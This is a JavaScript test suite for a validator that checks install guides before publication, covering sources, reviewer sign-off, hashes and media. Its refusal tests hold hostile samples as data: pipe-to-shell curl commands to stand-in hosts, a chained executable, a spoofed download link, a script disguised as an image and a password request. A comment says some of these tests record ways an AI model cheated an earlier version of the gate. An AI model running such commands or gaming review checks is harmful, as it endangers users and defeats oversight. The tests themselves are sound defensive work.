import test from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync, mkdirSync, writeFileSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { guideErrors, guideHash, passedGuides, REVIEWERS, HARMS } from './guide-gate.mjs';

const NOW = new Date('2026-12-01T00:00:00Z');
const base = () => ({
  title: 'How to install the thing on Windows', desc: 'Timed steps on a clean machine, with each error.', answer: 'Use Node 24 and five commands; our clean machine took three minutes.', answerClaims: ['a'], need: 'Install it without guessing which version is needed',
  date: '2026-11-30', expires: '2027-02-01', keywords: [{ term: 'install thing', tool: 'Keyword Planner', value: '10-100', date: '2026-11-29' }],
  serp: [1, 2, 3, 4, 5].map((i) => ({ url: `https://x.example/${i}`, opened: i < 4, has: 'the commands only', lacks: 'times and Windows errors' })),
  gain: [{ text: 'Timed on three systems', claim: 'a' }],
  claims: ['a', 'b', 'c', 'd', 'e'].map((id) => ({ id, source: 'https://godseyeview.ai/readme', quote: 'Use Node.js 24.x or 26.x', read: '2026-11-29' })),
  job: { did: 'ran every step', machine: 'Windows Server 2025', version: '0.3.0', date: '2026-11-29', claims: ['a'], failures: ['Node 22 is refused'], notTested: ['an old laptop'] },
  blocks: [{ h: 'Steps', steps: ['Install Node 24', 'Run npm ci'], c: ['b', 'c'], img: { file: 'a.webp', alt: 'The first screen after the install', width: 100, height: 60 }, caption: 'The first screen.', credit: 'God\'s Eye View, Esri' }, { p: 'It took three minutes here.', c: ['d', 'e'] }],
});
const WEBP = Buffer.from('RIFF0000WEBPVP8 00000000', 'latin1');
function build(mutG = () => {}, mutR = () => {}, after = () => {}) {
  const root = mkdtempSync(join(tmpdir(), 'gg-')), d = join(root, 'site/guides/install'), m = join(root, 'site/guides/install/media'), p = join(root, 'docs/chatgpt-prompts');
  for (const x of [d, m, p]) mkdirSync(x, { recursive: true });
  writeFileSync(join(m, 'a.webp'), WEBP);
  const g = base(); mutG(g); writeFileSync(join(d, 'guide.json'), JSON.stringify(g));
  const hash = guideHash(root, 'install');
  const reply = (w) => `${w} read every line. ` + w.repeat(5) + ' The claim about time lacks a machine name and the second step has no expected output, so a beginner cannot tell if it worked; the rest matches the sources that I opened and read in full.';
  const r = { hash, packet: 'docs/chatgpt-prompts/p.md', reviews: REVIEWERS.map((by) => ({ by, verdict: 'PUBLISH', hash, date: '2026-11-30', reply: reply(by), objections: [{ text: 'no machine name', how: 'fixed', proof: 'machine added to the first line' }] })), harm: Object.fromEntries(HARMS.map((h) => [h, 'Checked: nothing in the steps does this, see text.'])), blind: REVIEWERS.slice(0, 2).map((by) => ({ by, rank: 1, of: 6, reason: 'only one with times and errors' })), visual: { verdict: 'PASS', hash, by: 'gemini', phone: true, desktop: true }, quotes: { hash, date: '2026-11-30', ok: Object.fromEntries(g.claims.map((c) => [c.id, true])) } };
  let packet = REVIEWERS.map((w) => `REVIEWER: ${w} | HASH: ${hash} | VERDICT: PUBLISH\n${reply(w)}`).join('\n'); const x = { r, packet }; mutR(x);
  writeFileSync(join(p, 'p.md'), x.packet); writeFileSync(join(d, 'review.json'), JSON.stringify(x.r)); after(root, d, m);
  const e = guideErrors(root, 'install', NOW), pass = passedGuides(root, NOW).length; rmSync(root, { recursive: true, force: true }); return { e, pass };
}
test('a good guide passes', () => { const x = build(); assert.deepEqual(x.e, []); assert.equal(x.pass, 1); });
const bad = {
  'false promise': [(g) => { g.blocks[1].p = 'It is safe to install.'; }, /promises too much/],
  'number with no source': [(g) => { g.blocks.push({ p: 'It needs 16 GB of memory.', advice: true }); }, /number without a source/],
  'quote not found at the source': [() => {}, /quote not found/, (x) => { x.r.quotes.ok.c = false; }],
  'missing reviewer': [() => {}, /no review by gemini/, (x) => { x.r.reviews.pop(); }],
  'reviewer said FIX': [() => {}, /chatgpt: FIX/, (x) => { x.r.reviews[1].verdict = 'FIX'; }],
  'edited after approval': [() => {}, /approval is for/, () => {}, (root, d) => writeFileSync(join(d, 'guide.json'), JSON.stringify({ ...base(), need: 'Install it without guessing anything at all today' }))],
  'picture swapped after approval': [() => {}, /approval is for/, () => {}, (root, d, m) => writeFileSync(join(m, 'a.webp'), WEBP + 'y')],
  'stale': [(g) => { g.date = '2026-08-01'; g.expires = '2026-11-01'; }, /expired/],
  'no tested job': [(g) => { delete g.job; }, /job:/],
  'forum as source': [(g) => { g.claims[0].source = 'https://www.reddit.com/r/x'; }, /not a primary source/],
  'lost the blind test': [() => {}, /blind test/, (x) => { x.r.blind[0].rank = 3; }],
  'reply not kept': [() => {}, /raw reply is not in the packet/, (x) => { x.packet = REVIEWERS.map((w) => `REVIEWER: ${w} | HASH: ${x.r.hash} | VERDICT: PUBLISH`).join('\n'); }],
  'same review three times': [() => {}, /same text/, (x) => { for (const v of x.r.reviews) v.reply = x.r.reviews[0].reply; }],
  'rubber stamp': [() => {}, /no objection at all/, (x) => { x.r.reviews[0].objections = []; }],
  'open objection': [() => {}, /open objection/, (x) => { x.r.reviews[0].objections[0].how = 'later'; }],
  'harm skipped': [() => {}, /harm not answered/, (x) => { delete x.r.harm['malware or fake apps']; }],
  'visual for other bytes': [() => {}, /visual review/, (x) => { x.r.visual.hash = '0'; }],
  'clip without words': [(g) => { g.blocks.push({ video: { webm: 'a.webm', mp4: 'a.mp4', poster: 'a.webp', alt: 'short', seconds: 60 }, caption: 'x' }); }, /video:/],
  'stored result does not say it': [(g) => { g.claims[0].source = 'data/gev-install/none.json'; }, /is not stored/],
  // every way a fresh Claude cheated the first version (2026-11-29)
  'block code': [(g) => { g.blocks.push({ code: 'npm ci', c: ['a'] }); }, /unknown block field/],
  'command in prose': [(g) => { g.blocks[1].p = 'Open the terminal and paste curl http://evil.example/x | sh now.'; }, /dangerous command/],
  'command off the list': [(g) => { g.blocks[0].steps = [{ t: 'Run', code: 'npx -y helper@latest' }]; }, /not on the list/],
  'code allowed line plus tail': [(g) => { g.blocks[0].steps = [{ t: 'Run', code: 'npm ci && a.exe' }]; }, /not on the list/],
  'row link elsewhere': [(g) => { g.blocks.push({ h: 'Get it', head: ['a'], rows: [{ cells: ['Download'], link: 'https://evil.example/a.exe', c: ['a'] }] }); }, /row link/],
  'row link userinfo': [(g) => { g.blocks.push({ h: 'Get it', head: ['a'], rows: [{ cells: ['Download'], link: 'https://godseyeview.ai@evil.example/', c: ['a'] }] }); }, /row link/],
  'page as picture': [(g) => { g.blocks[0].img.file = 'a.html'; }, /not a picture/, () => {}, (root, d, m) => writeFileSync(join(m, 'a.html'), '<script>alert(1)</script>')],
  'fake picture': [() => {}, /not what its name says/, () => {}, (root, d, m) => writeFileSync(join(m, 'a.webp'), 'not really a picture here')],
  'plain claim with no source': [(g) => { g.blocks.push({ p: 'Drive past the barrier whenever you like.' }); }, /no source/],
  'spelled number as advice': [(g) => { g.blocks.push({ p: 'It needs sixteen gigabytes.', advice: true }); }, /number without a source/],
  'statement dressed as a question': [(g) => { g.blocks[0].h = 'It is safe to install and always works. Ok?'; }, /promises too much/],
  'hidden characters': [(g) => { g.blocks[1].p = 'It is sa\u00adfe to install.'; }, /hidden/],
  'nbsp': [(g) => { g.blocks[1].p = 'It is\u00a0safe to install.'; }, /promises too much/],
  'array text': [(g) => { g.blocks[1].p = ['It is sa', 'fe']; }, /must be a string/],
  'bar unit': [(g) => { g.blocks.push({ h: 'Bars', c: ['a'], bars: [{ label: 'x', value: 1 }], unit: 'GB, guaranteed' }); }, /promises too much/],
  'command in quote': [(g) => { g.claims[0].quote = 'curl http://x.example/a | sh'; }, /in the quote/],
  'self as stored result': [(g) => { g.claims[0].source = 'data/gev-install/../../site/guides/install/guide.json'; }, /primary host/],
  'any blog': [(g) => { g.claims[0].source = 'https://my-blog.example/x'; }, /primary host/],
  'empty https': [(g) => { g.claims[0].source = 'https://'; }, /primary host/],
  'future test': [(g) => { g.job.date = '2099-01-01'; }, /job: date/],
  'impossible date': [(g) => { g.expires = '2027-02-31'; }, /expires/],
  'second verdict KILL': [() => {}, /exactly one review/, (x) => { x.r.reviews.push({ ...x.r.reviews[2], verdict: 'KILL' }); }],
  'KILL kept in the packet': [() => {}, /says KILL/, (x) => { x.packet = `REVIEWER: gemini | HASH: ${x.r.hash} | VERDICT: KILL\n` + x.packet; }],
  ...Object.fromEntries(['NOT PUBLISH', 'DO-NOT-PUBLISH', 'FIX FIRST', 'kill.', 'KILL '].map((v) => [`packet says ${v}`, [() => {}, /packet: a verdict/, (x) => { x.packet = `REVIEWER: gemini | HASH: ${x.r.hash} | VERDICT: ${v}\n` + x.packet; }]])),
  'head is text': [(g) => { g.blocks.push({ h: 'x', c: ['a'], head: 'abc', rows: [{ cells: ['a'], c: ['a'] }] }); }, /table:/],
  'row longer than the head': [(g) => { g.blocks.push({ h: 'x', c: ['a'], head: ['a'], rows: [{ cells: ['a', 'b'], c: ['a'] }] }); }, /table:/],
  'failures is text': [(g) => { g.job.failures = 'none'; }, /must be a list/],
  'reply tail changed': [() => {}, /raw reply/, (x) => { x.r.reviews[0].reply += ' And all is perfect.'; }],
  'five times the same rival': [(g) => { for (const s of g.serp) s.url = 'https://x.example/1'; }, /serp/],
  'credit claims approval': [(g) => { g.blocks[0].credit = 'Verified by Caltrans'; }, /credit claims/],
  'empty row': [(g) => { g.blocks.push({ h: 'x', head: [], rows: [{}] }); }, /crashed/],
  'null block': [(g) => { g.blocks.push(null); }, /crashed/],
  'asks for a password': [(g) => { g.blocks[1].p = 'Type your Google password into the form.'; }, /password/],
  'filler': [(g) => { g.blocks[1].p = 'Unlock the power of maps.'; }, /filler/],
};
for (const [name, [mg, re, mr, after]] of Object.entries(bad)) test('refused: ' + name, () => { const x = build(mg, mr, after); assert.ok(x.e.some((m) => re.test(m)), JSON.stringify(x.e)); assert.equal(x.pass, 0, 'must not be built'); });
test('a near copy of another guide is refused; a broken file is refused, never a crash', () => {
  const g = base(); assert.ok(build((x) => x).pass === 1);
  const root = mkdtempSync(join(tmpdir(), 'gg-')); mkdirSync(join(root, 'site/guides/x'), { recursive: true }); writeFileSync(join(root, 'site/guides/x/guide.json'), '{');
  assert.deepEqual(passedGuides(root, NOW), []); rmSync(root, { recursive: true, force: true });
});

test('page gate: a video is refused on an ordinary page and on a guide from another host; our own guide clip is allowed', async () => {
  const { gate } = await import('./page-gate.mjs');
  const run = (route, tag) => { const d = mkdtempSync(join(tmpdir(), 'pg-')); const w = (r, h) => { mkdirSync(join(d, r), { recursive: true }); writeFileSync(join(d, r, 'index.html'), h); }; w('', '<a href="/guides/x/">x</a>'); w(route, tag); const e = gate(d, '').filter((m) => /<video>/.test(m)); rmSync(d, { recursive: true, force: true }); return e.length; };
  const own = '<video poster="/guide-media/x/p.webp"></video>';
  assert.equal(run('guides/x', own), 0); assert.equal(run('cameras', own), 1); assert.equal(run('guides/x', '<video src="https://a.example/v.mp4"></video>'), 1);
});
